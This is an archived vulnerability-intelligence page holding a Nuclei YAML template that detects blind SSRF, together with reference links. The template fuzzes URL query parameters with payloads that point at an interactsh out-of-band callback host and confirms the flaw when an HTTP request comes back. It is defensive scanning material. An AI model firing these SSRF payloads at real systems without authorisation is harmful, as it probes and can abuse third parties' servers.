---
title: 'blind-ssrf: Blind SSRF OAST Detection'
cve: ''
severity: 中危
type: ''
vendor: ''
product: blind-ssrf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssrf/blind-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/AFUG-2GKouO8XLEZOFf6ZJlNjw76rWScYG477NmuACmDN4zglgUN10RWZXLCkJCMdYVuM7IFYyo0ow
references:
- https://portswigger.net/web-security/ssrf/blind
- https://www.youtube.com/watch?v=AzBAHw6FZto
- https://www.aptive.co.uk/blog/what-is-blind-ssrf/
- https://www.resecurity.com/blog/article/blind-ssrf-to-rce-vulnerability-exploitation
- https://haft.fr/Portswigger-Labs/SSRF/blind-ssrf-with-out-of-band-detection
- https://medium.com/@fatimahasan022/exploiting-blind-ssrf-730e5ee9c0f6
- https://wpsites.ucalgary.ca/jacobson-cpsc/2024/10/29/exploring-blind-ssrf-server-side-request-forgery-and-mitigations/
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery
- https://github.com/assetnote/blind-ssrf-chains
- https://tcm-sec.com/find-and-exploit-blind-ssrf-with-out-of-band-oob-techniques/
- https://portswigger.net/web-security/ssrf/blind/lab-out-of-band-detection
---

# blind-ssrf: Blind SSRF OAST Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AFUG-2GKouO8XLEZOFf6ZJlNjw76rWScYG477NmuACmDN4zglgUN10RWZXLCkJCMdYVuM7IFYyo0ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：blind-ssrf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: blind-ssrf

info:
  name: Blind SSRF OAST Detection
  author: pdteam,AmirHossein Raeisi
  severity: medium
  metadata:
    max-request: 3
  tags: ssrf,dast,oast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      ssrf:
        - "{{interactsh-url}}"
        - "{{FQDN}}.{{interactsh-url}}"
        - "{{RDN}}.{{interactsh-url}}"
        - "{{FQDN}}@{{interactsh-url}}"
        - "{{RDN}}@{{interactsh-url}}"

    fuzzing:
      - part: query
        mode: single
        values:
          - "https?://" # Replace HTTP URLs with alternatives
          - "\\./.*" # Replace path parameters with ssrf payloads
        fuzz:
          - "https://{{ssrf}}"

    stop-at-first-match: true
    matchers:
      - type: word
        part: interactsh_protocol  # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 490a0046304402204f5689b30c3f94560c914b824916630f62b30706ea13dac96132350cf11edcdb022057a1c782332e4a02cff196012cb4b88cf0492cebb61afbc7064646f14f6bfcb1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_blind-ssrf-blind-ssrf-oast-detection.yaml`](../../pocs/2025/2025_blind-ssrf-blind-ssrf-oast-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssrf/blind-ssrf.yaml
- https://portswigger.net/web-security/ssrf/blind
- https://www.youtube.com/watch?v=AzBAHw6FZto
- https://www.aptive.co.uk/blog/what-is-blind-ssrf/
- https://www.resecurity.com/blog/article/blind-ssrf-to-rce-vulnerability-exploitation
- https://haft.fr/Portswigger-Labs/SSRF/blind-ssrf-with-out-of-band-detection
- https://medium.com/@fatimahasan022/exploiting-blind-ssrf-730e5ee9c0f6
- https://wpsites.ucalgary.ca/jacobson-cpsc/2024/10/29/exploring-blind-ssrf-server-side-request-forgery-and-mitigations/
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery
- https://github.com/assetnote/blind-ssrf-chains
- https://tcm-sec.com/find-and-exploit-blind-ssrf-with-out-of-band-oob-techniques/
- https://portswigger.net/web-security/ssrf/blind/lab-out-of-band-detection
